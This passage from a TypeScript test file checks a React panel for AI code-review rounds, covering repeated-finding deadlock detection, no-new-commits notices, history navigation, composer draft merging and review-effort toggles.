        onSendFindings={(text) => { sent.push(text); }}
        onLiveChange={(live) => { if (live) roundsLive = live; }}
      />,
    );
    await flush();
    return stream;
  }

  it("sends a finding repeated in round 2 back once more, telling the task to look for a different cause", async () => {
    const sent: string[] = [];
    const stream = await mountRounds([repeatR2(), repeatR1()], sent);

    const advice = advised()!;
    expect(advice.action).toBe("send_findings");
    expect(advice.text).toContain("Recommended: Send findings to task.");
    expect(advice.text).toContain("Round 2: the reviewer still sees “Restore deleted legacy endpoint” after the fix.");
    expect(advice.text).toContain("looks for a different cause");
    // Sending is the step: its button is the one marked for the card to press, and the message says the last fix did not work.
    const sendBtn = byTestId(container, "review-lifecycle-send-back-btn");
    expect(sendBtn.getAttribute("data-prominence")).toBe("primary");
    expect(sendBtn.getAttribute("data-recommended")).toBe("true");
    click(sendBtn);
    await flush();
    expect(sent).toHaveLength(1);
    expect(sent[0]).toContain("Restore deleted legacy endpoint (still open after the last fix)");
    expect(sent[0]).toContain("Look for a different cause instead of repeating that fix.");
    stream.close();
  });

  it("leaves a first round's message, and a finding that is new this round, without the repeat note", () => {
    const fresh = makeRun({ id: "r2", round: 2, commitSha: "bbb33334444", verdict: "changes_requested",
      findings: [{ severity: "blocker", file: "src/search.ts", line: 15, title: "Unescaped SQL filter", detail: "Parameterize query." }] });
    expect(formatFindingsForTask(repeatR1())).not.toContain("still open");
    expect(formatFindingsForTask(fresh, repeatR1())).not.toContain("still open");
    // A second look at the same commit repeats its findings because nothing changed, not because a fix failed.
    expect(formatFindingsForTask(repeatR2({ commitSha: "aaa11112222" }), repeatR1())).not.toContain("still open");
    expect(formatFindingsForTask(repeatR2(), repeatR1())).toContain("still open after the last fix");
  });

  it("shows the decision card at once when the task's reply disputes a finding repeated in round 2", async () => {
    const disputed = repeatR2({ coderReply: "I disagree: restore deleted legacy endpoint is not needed, clients moved to v2." });
    const stream = await mountRounds([disputed, repeatR1()]);
    const advice = advised()!;
    expect(advice.text).toContain("Recommended: Decide in chat.");
    expect(advice.text).toContain("disputed behavior");
    expect(roundsLive!.evidence.coder).toContain("I disagree");
    expect(byTestId(container, "review-lifecycle-send-back-btn").getAttribute("data-prominence")).toBe("secondary");
    stream.close();
  });

  it("shows the decision card when a finding is still repeated in round 3, and demotes Send findings to task from primary CTA", async () => {
    const r3 = makeRun({
      id: "r3", round: 3, commitSha: "ccc55556666", verdict: "changes_requested", findings: endpointBlocker("Still removed."),
    });
    const stream = await mountRounds([r3, repeatR2({ sentBackAt: "2026-12-08T11:00:00Z" }), repeatR1()]);

    const advice = advised()!;
    expect(advice.text).toContain("Recommended: Decide in chat.");
    expect(advice.text).toContain("Round 3 still flags");
    // What the decision is about, as the panel reports it for the card: the finding, and no reply it can
    // read (the card then says the history is missing or ambiguous).
    expect(roundsLive!.evidence.latestRound?.title).toContain("Restore deleted legacy endpoint");
    expect(roundsLive!.evidence.coder).toBeFalsy();
    expect(roundsLive!.evidence.unanswered).toBeFalsy();
    // Replaces the softer churn notice
    expect(byTestIdOptional(container, "review-churn-notice")).toBeUndefined();

    // Both Send findings buttons are demoted from primary CTA
    const bannerSendBtn = byTestId(container, "review-lifecycle-send-back-btn");
    expect(bannerSendBtn.getAttribute("data-prominence")).toBe("secondary");
    expect(bannerSendBtn.getAttribute("class") ?? "").not.toContain("project-chat-pr-primary");

    const cardSendBtn = byTestId(container, "review-send-findings-btn");
    expect(cardSendBtn.getAttribute("data-prominence")).toBe("secondary");
    expect(cardSendBtn.getAttribute("class") ?? "").not.toContain("project-chat-pr-primary");
    stream.close();
  });

  it("does not call a re-review of the same commit a deadlock", () => {
    const blocker = (title: string, detail: string) =>
      [{ severity: "blocker" as const, file: "src/auth.ts", line: 42, title, detail }];
    const r1 = makeRun({ id: "r1", round: 1, commitSha: "c1", verdict: "changes_requested", findings: blocker("Missing legacy token fallback", "Keep it.") });
    // The task's turn failed and committed nothing: Round 2 reviewed the same commit and repeats Round 1.
    const r2Same = makeRun({ id: "r2", round: 2, commitSha: "c1", verdict: "changes_requested", findings: blocker("Legacy token fallback still missing", "Still missing.") });
    expect(detectReviewDeadlock([r2Same, r1])).toBeNull();
    expect(detectNoNewCommits([r2Same, r1])).toEqual({ round: 2, sinceRound: 1 });

    // Any number of rounds on that one commit is still not a deadlock, and counts from the first of them.
    const r3Same = makeRun({ id: "r3", round: 3, commitSha: "c1", verdict: "changes_requested", findings: blocker("Legacy token fallback still missing", "Still.") });
    expect(detectReviewDeadlock([r3Same, r2Same, r1])).toBeNull();
    expect(detectNoNewCommits([r3Same, r2Same, r1])).toEqual({ round: 3, sinceRound: 1 });

    // A head that moved only by merging the base in has the same feature diff: the same work.
    const r1Hashed = makeRun({ ...r1, diffHash: "same-diff" });
    const r2Synced = makeRun({ ...r2Same, commitSha: "c1-merged", diffHash: "same-diff" });
    expect(detectReviewDeadlock([r2Synced, r1Hashed])).toBeNull();
    expect(detectNoNewCommits([r2Synced, r1Hashed])).toEqual({ round: 2, sinceRound: 1 });

    // A failed or canceled run in between changes nothing: the last completed round is what is compared.
    const canceled = makeRun({ id: "rx", round: 2, commitSha: "c1", status: "canceled", verdict: null, findings: [] });
    expect(detectNoNewCommits([r3Same, canceled, r1])).toEqual({ round: 3, sinceRound: 1 });

    // Repeat rounds on one commit do not add to the count either: two commits reviewed is two rounds, not three.
    const r3New = makeRun({ id: "r3-new", round: 3, commitSha: "c2", verdict: "changes_requested", findings: blocker("Unrelated wording entirely", "Other.").map((f) => ({ ...f, file: "src/other.ts" })) });
    expect(detectReviewDeadlock([r3New, r2Same, r1])).toBeNull();
    expect(detectNoNewCommits([r3New, r2Same, r1])).toBeNull();

    // New commits with the same blocker is the real thing.
    const r3Repeat = makeRun({ id: "r3-rep", round: 3, commitSha: "c2", verdict: "changes_requested", findings: blocker("Legacy token fallback still missing", "Still missing.") });
    expect(detectReviewDeadlock([r3Repeat, r2Same, r1])).toMatchObject({ round: 3, consecutiveRounds: 2, reason: "repeating_blockers" });
  });

  it("shows a no-new-commits notice in place of the deadlock callout, and warns before re-reviewing an unmoved head", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const findings = [{ severity: "blocker" as const, file: "src/auth.ts", line: 20, title: "Restore deleted legacy endpoint", detail: "Endpoint was removed." }];
    const r1 = makeRun({ id: "r1", round: 1, commitSha: "aaa11112222", verdict: "changes_requested", sentBackAt: "2026-12-08T10:00:00Z", findings });
    const r2 = makeRun({ id: "r2", round: 2, commitSha: "aaa11112222", verdict: "changes_requested", findings });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: r2, history: [r2, r1], headSha: "aaa11112222", stale: false }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={() => {}}
      />,
    );
    await flush();

    expect(byTestIdOptional(container, "review-deadlock-callout")).toBeUndefined();
    expect(byTestIdOptional(container, "review-churn-notice")).toBeUndefined();
    const notice = byTestId(container, "review-no-new-commits-notice");
    expect(notice.textContent).toContain("No new commits since Round 1 — the task has not committed fixes yet.");
    // Sending the findings stays the primary action: nothing is deadlocked.
    expect(byTestId(container, "review-lifecycle-send-back-btn").getAttribute("data-prominence")).toBe("primary");
    // Re-review is still allowed (another model may be wanted), with the reason it would repeat.
    const warning = byTestId(container, "review-rerun-unchanged-warning");
    expect(warning.textContent).toContain("No new commits since Round 2");
    expect(warning.textContent).toContain("aaa1111");
    expect(byTestId(container, "review-run-btn").getAttribute("title")).toContain("No new commits since Round 2");
    stream.close();
  });

  it("shows the selected round, copies earlier findings as a reference and only hands off current evidence", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.stubGlobal("navigator", { clipboard: { writeText } });
    const blocker = { severity: "blocker" as const, file: "cart.ts", line: 18,
      title: "Shipping on empty carts", detail: "An empty cart qualifies.", suggestedFix: "Check item count first." };
    const old = makeRun({ round: 1, findings: [blocker], sentBackAt: "2026-01-01" });
    const middle = makeRun({ round: 2, id: "second", verdict: "approve", summary: "Approved with one note.",
      findings: [{ severity: "warning", title: "Rounding", detail: "Totals can differ by one cent." }] });
    const current = makeRun({ round: 3, id: "third", verdict: "approve", summary: "Safe to merge.",
      findings: [{ ...blocker, severity: "warning", title: "Test coverage", detail: "No empty cart test.", suggestedFix: "Add an empty cart case." }] });
    const snapshot = makeSnapshot({ latest: current, history: [current, middle, old] });
    const latestReview = summaryFromSnapshot(snapshot);
    expect(chatClient.taskReviewState(latestReview).state).toBe("advisory");
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(snapshot);
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    const insert = vi.fn();
    const live = vi.fn();
    mount(<TaskReviewPanel project="test" session="test" task={makeTask({ latestReview })}
      onLiveChange={live} availableModels={SAMPLE_MODELS} onSendFindings={insert} />);
    await flush();
    expect(byTestId(container, "review-findings").textContent).toContain("Add an empty cart case.");
    const select = byTestId(container, "review-history-select");
    setSelectValue(select, "second");
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Approved");
    expect(byTestId(container, "review-findings").textContent).toContain("Totals can differ by one cent.");
    setSelectValue(select, old.id);
    expect(byTestIdOptional(container, "review-superseded-details")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Changes requested");
    const findings = byTestId(container, "review-findings").textContent;
    for (const text of ["blocker", "cart.ts:18", blocker.title, blocker.detail, blocker.suggestedFix]) {
      expect(findings).toContain(text);
      expect(formatTargetedFixForTask(old).toLowerCase()).toContain(text.toLowerCase());
    }
    click(byTestId(container, "review-copy-findings"));
    await flush();
    const copied = writeText.mock.calls[0]![0];
    expect(copied).toContain("Earlier review · Round 1 · abcdef1");
    expect(copied).toContain(blocker.suggestedFix);
    expect(sentReviewHeader(copied)).toBeUndefined();
    expect(insert).not.toHaveBeenCalled();
    expect(live.mock.calls.at(-1)?.[0].summary).toMatchObject({ id: "third", verdict: "approve", warningCount: 1 });
    setSelectValue(select, current.id);
    click(byTestId(container, "review-lifecycle-send-back-btn"));
    expect(insert).toHaveBeenCalledWith(expect.stringContaining("[WARNING] (cart.ts:18) Test coverage"), "third");
    expect(insert.mock.calls[0]![0]).toContain("No empty cart test.");
    expect(insert.mock.calls[0]![0]).toContain("Suggested fix: Add an empty cart case.");
    expect(insert.mock.calls[0]![0]).not.toContain(blocker.title);
    stream.close();
  });

  it("shows why a verdict is missing in Details and retries the same head only on request", async () => {
    const run = makeRun({ verdict: null, round: 3, summary: "I couldn't read the last file.",
      resultIssue: "The reviewer wrote a reply but left out the verdict block.", findings: [] });
    const snapshot = makeSnapshot({ latest: run, history: [run], lane: "deep" });
    const task = makeTask({ latestReview: summaryFromSnapshot(snapshot) });
    expect(chatClient.taskStatus(task).label).toBe("No verdict · re-review");
    expect(chatClient.taskProgress({ ...task, lane: "fast" }).sentence).not.toContain("ready to ship");
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus({ headSha: run.commitSha }));
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(snapshot);
    const start = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({ ok: true, reviewId: "retry", model: run.model });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    mount(<TaskDetailsDrawer project={{ key: "meridian", name: "Test", folder: "project" }}
      sessionId={task.id} task={task} models={SAMPLE_MODELS} signalKey="test" onClose={() => {}} />);
    await flush();
    expect(byTestId(container, "pr-review-pill").textContent).toContain("No verdict");
    expect(container.textContent).not.toMatch(/ready to ship|approved/i);
    expect(byTestId(container, "review-lifecycle-detail").textContent).toContain(run.resultIssue);
    expect(byTestId(container, "review-summary").textContent).toBe(run.summary);
    expect(byTestIdOptional(container, "review-rerun-unchanged-warning")).toBeUndefined();
    expect(start).not.toHaveBeenCalled();
    const retry = byTestId(container, "review-stale-rerun-btn");
    expect(retry.disabled).toBe(false);
    click(retry);
    await flush();
    expect(start).toHaveBeenCalledWith(expect.objectContaining({ session: task.id, lane: "deep", effort: "deep" }));
    stream.close();
  });

  it("prevents sending findings from a superseded older round when viewing history", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const r1 = makeRun({
      id: "r1",
      round: 1,
      commitSha: "aaa11112222",
      verdict: "changes_requested",
      findings: [{ severity: "blocker", title: "Old Round 1 blocker", detail: "Stale finding." }],
    });
    const r2 = makeRun({
      id: "r2",
      round: 2,
      commitSha: "bbb33334444",
      verdict: "changes_requested",
      findings: [{ severity: "warning", title: "Round 2 warning", detail: "Newer finding." }],
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: r2, history: [r2, r1], headSha: "bbb33334444", stale: false }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    const onSendFindings = vi.fn();

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2 })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={onSendFindings}
      />,
    );
    await flush();

    // Switch history selector to older Round 1
    setSelectValue(byTestId(container, "review-history-select"), "r1");
    await flush();

    const sendBtn = byTestId(container, "review-send-findings-btn");
    expect(sendBtn.disabled).toBe(true);
    expect(sendBtn.getAttribute("data-superseded-send")).toBe("true");
    expect(sendBtn.textContent).toBe("Superseded by Round 2");
    click(sendBtn);
    await flush();
    expect(onSendFindings).not.toHaveBeenCalled();
    stream.close();
  });

  it("replaces an earlier automated review send-back draft in the composer instead of appending", () => {
    const r1Draft = formatFindingsForTask(makeRun({
      id: "r1",
      commitSha: "aaa11112222",
      verdict: "changes_requested",
      summary: "Old summary.",
      findings: [{ severity: "blocker", title: "Old blocker", detail: "Fix old blocker." }],
    }));
    const r2Draft = formatFindingsForTask(makeRun({
      id: "r2",
      commitSha: "bbb33334444",
      verdict: "changes_requested",
      summary: "New summary.",
      findings: [{ severity: "warning", title: "New warning", detail: "Fix new warning." }],
    }));

    // Empty draft -> uses incoming
    expect(mergeComposerInsert("", r2Draft, true)).toBe(r2Draft);

    // Earlier automated send-back draft -> replaced completely with latest
    const replaced = mergeComposerInsert(r1Draft, r2Draft, true);
    expect(replaced).toBe(r2Draft);
    expect(replaced).not.toContain("Old blocker");
    expect(replaced).toContain("New warning");

    // User note before earlier send-back draft -> preserves user note, replaces only the stale review draft
    const withPrefix = mergeComposerInsert(`Also check tests.\n\n${r1Draft}`, r2Draft, true);
    expect(withPrefix).toBe(`Also check tests.\n\n${r2Draft}`);
    expect(withPrefix).not.toContain("Old blocker");

    // User note typed AFTER earlier send-back draft -> preserves trailing note when replacing exact prior insert
    const withSuffix = mergeComposerInsert(`${r1Draft}\n\nIgnore finding 2, keep X.`, r2Draft, true, r1Draft);
    expect(withSuffix).toBe(`${r2Draft}\n\nIgnore finding 2, keep X.`);
    expect(withSuffix).not.toContain("Old blocker");
    expect(withSuffix).toContain("New warning");

    // User notes both BEFORE and AFTER earlier send-back draft -> preserves both notes
    const withBoth = mergeComposerInsert(`Before note.\n\n${r1Draft}\n\nAfter note.`, r2Draft, true, r1Draft);
    expect(withBoth).toBe(`Before note.\n\n${r2Draft}\n\nAfter note.`);

    // Unrelated user note -> keeps user note and appends review draft
    expect(mergeComposerInsert("Quick note:", r2Draft, true)).toBe(`Quick note:\n\n${r2Draft}`);
  });

  it("auto-selects Deep effort when suggestedEffort is deep, honors manual override, resets on task switch, and badges completed deep runs", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({
        uiFilesTouched: false,
        suggestedEffort: "deep",
        suggestedEffortReason: "Touches high-risk paths (auth)",
      }),
    );
    const startSpy = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({
      ok: true,
      reviewId: "rev-effort-1",
      model: "codex:gpt-6.2-sol",
    });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-deep"
        task={makeTask({ commits: 2 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    const standardBtn = byTestId(container, "review-effort-standard");
    const deepBtn = byTestId(container, "review-effort-deep");
    expect(deepBtn.getAttribute("aria-pressed")).toBe("true");
    expect(standardBtn.getAttribute("aria-pressed")).toBe("false");
    expect(byTestId(container, "review-effort-hint").textContent).toContain("Touches high-risk paths (auth)");

    // Starting immediately sends the auto-suggested "deep" effort
    click(byTestId(container, "review-run-btn"));
    await flush();
    expect(startSpy).toHaveBeenLastCalledWith({
      project: "meridian",
      session: "sess-deep",
      model: "codex:gpt-6.2-sol",
      verifyUi: false,
      effort: "deep",
      lane: "standard",
    });

    // Manual override to Standard survives a subsequent snapshot event suggesting deep
    click(standardBtn);
    await flush();
    expect(standardBtn.getAttribute("aria-pressed")).toBe("true");
    expect(deepBtn.getAttribute("aria-pressed")).toBe("false");

    const completedDeepRun = makeRun({
      id: "rev-effort-1",
      effort: "deep",
      status: "completed",
      verdict: "approve",
      findings: [],
    });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({
          latest: completedDeepRun,
          history: [completedDeepRun],
          uiFilesTouched: false,
          suggestedEffort: "deep",
          suggestedEffortReason: "Touches high-risk paths (auth)",
        }),
      });
    });
    await flush();

    // Manual override stayed on Standard, and the completed deep run displays the Deep review badge
    expect(standardBtn.getAttribute("aria-pressed")).toBe("true");
    expect(byTestId(container, "review-effort-pill").textContent).toBe("Deep review");

    click(byTestId(container, "review-run-btn"));
    await flush();
    expect(startSpy).toHaveBeenLastCalledWith({
      project: "meridian",
      session: "sess-deep",
      model: "codex:gpt-6.2-sol",
      verifyUi: false,
      effort: "standard",
      lane: "standard",
    });

    // Switching to another task resets the manual override back to the new task's suggestion
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({
        uiFilesTouched: false,
        suggestedEffort: "deep",
        suggestedEffortReason: "Large diff (912 changed source lines)",
      }),
    );
    const stream2 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream2.response);
    act(() => {
      root!.render(
        <TaskReviewPanel
          project="meridian"
          session="sess-other"
          task={makeTask({ commits: 1 })}
          availableModels={SAMPLE_MODELS}
        />,
      );
    });
    await flush();
    expect(byTestId(container, "review-effort-deep").getAttribute("aria-pressed")).toBe("true");
    expect(byTestId(container, "review-effort-hint").textContent).toContain("912 changed source lines");

    stream.close();
    stream2.close();
  });

  it("defaults effort toggle to Standard when suggestedEffort is standard and omits Deep review badge on standard runs", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const standardRun = makeRun({
      id: "rev-std",
      effort: "standard",
      status: "completed",
      verdict: "approve",
      findings: [],
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({
        latest: standardRun,
        history: [standardRun],
        uiFilesTouched: false,
        suggestedEffort: "standard",
      }),
    );
    const startSpy = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({
      ok: true,
      reviewId: "rev-deep-manual",
      model: "codex:gpt-6.2-sol",
    });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-std"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    expect(byTestId(container, "review-effort-standard").getAttribute("aria-pressed")).toBe("true");
    expect(byTestId(container, "review-effort-deep").getAttribute("aria-pressed")).toBe("false");
    expect(byTestIdOptional(container, "review-effort-hint")).toBeUndefined();
    expect(byTestIdOptional(container, "review-effort-pill")).toBeUndefined();

    // User can manually switch to Deep and start
    click(byTestId(container, "review-effort-deep"));
    await flush();
    click(byTestId(container, "review-run-btn"));
    await flush();
    expect(startSpy).toHaveBeenLastCalledWith({
      project: "meridian",
      session: "sess-std",
      model: "codex:gpt-6.2-sol",
      verifyUi: false,
      effort: "deep",
      lane: "standard",
    });

    stream.close();
  });
});
